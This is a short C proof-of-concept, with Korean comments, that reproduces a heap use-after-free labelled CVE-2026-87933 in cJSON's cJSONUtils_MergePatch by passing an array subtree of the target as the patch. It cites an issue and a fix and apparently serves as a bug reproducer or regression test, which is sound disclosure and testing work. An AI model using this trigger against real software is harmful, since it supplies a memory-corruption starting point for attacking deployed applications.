/* CVE-2026-87933: heap-use-after-free in cJSONUtils_MergePatch
 * patch가 target 내부의 비객체 서브트리일 때 발생 (issue #1060, fix #1065). */
#include <stdlib.h>
#include <stdio.h>
#include "cJSON.h"
#include "cJSON_Utils.h"
int main(void){
    cJSON *target = cJSON_Parse("{\"a\":[1,2,3]}");
    /* target 내부의 배열 서브트리를 patch로 사용 (비객체) */
    cJSON *patch = cJSON_GetObjectItem(target, "a");
    cJSON *merged = cJSONUtils_MergePatch(target, patch);
    char *s = merged ? cJSON_PrintUnformatted(merged) : NULL;
    printf("merged: %s\n", s ? s : "(null)");
    if(s) free(s);
    cJSON_Delete(merged);
    return 0;
}
